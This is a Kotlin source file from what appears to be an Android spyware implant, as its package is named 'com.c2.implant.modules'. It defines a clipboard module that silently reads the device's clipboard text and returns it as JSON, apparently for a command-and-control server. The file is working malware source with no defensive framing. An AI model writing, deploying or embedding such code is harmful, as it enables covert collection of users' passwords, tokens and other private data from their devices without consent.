package com.c2.implant.modules

import android.content.ClipboardManager
import android.content.Context
import kotlinx.serialization.json.*

class ClipboardModule : Module {
    override val name = "clipboard"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE)
                as ClipboardManager
            val clip = cm.primaryClip
            val text = if (clip != null && clip.itemCount > 0)
                clip.getItemAt(0).coerceToText(ctx).toString() else ""
            buildJsonObject { put("status", "ok"); put("text", text) }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "clip_failed:${t.message}")
            }
        }
    }
}
